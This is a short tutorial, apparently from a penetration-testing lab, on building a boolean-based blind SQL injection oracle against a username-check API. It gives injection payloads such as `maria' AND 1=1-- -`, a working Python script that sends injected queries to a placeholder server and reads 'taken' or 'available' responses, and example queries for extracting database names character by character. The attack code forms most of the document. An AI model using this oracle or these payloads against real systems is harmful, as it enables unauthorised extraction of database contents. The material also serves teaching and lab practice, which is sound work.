# Designing the Oracle

## 1. Concept

An oracle is a function that sends an arbitrary query q to the server and returns true or false based on the binary response. Because maria is known to exist, appending `' AND q-- -` keeps the result taken when q is true and flips it to available when q is false.

```sql
SELECT Username FROM Users WHERE Username = 'maria' AND q-- -'
```

```sql
maria' AND 1=1-- -    -- taken     (true)
maria' AND 1=0-- -    -- available (false)
```

Note: use a username that is already taken (e.g. maria, or any account you register). A true query must map to taken, otherwise every answer comes back available.

---

## 2. Oracle (Python)

```python
#!/usr/bin/python3
import requests, json, sys
from urllib.parse import quote_plus

target = "maria"   # a username we know is taken

def oracle(q):
    p = quote_plus(f"{target}' AND ({q})-- -")
    r = requests.get(f"http://SERVER_IP/api/check-username.php?u={p}")
    return json.loads(r.text)['status'] == 'taken'

assert oracle("1=1")
assert not oracle("1=0")
```

---

## 3. Example Queries

```sql
(select count(*) from users) > 0           -- does the users table have rows?
(select substring(db_name(),5,1)) = 'a'    -- is the 5th char of db_name 'a'?
```
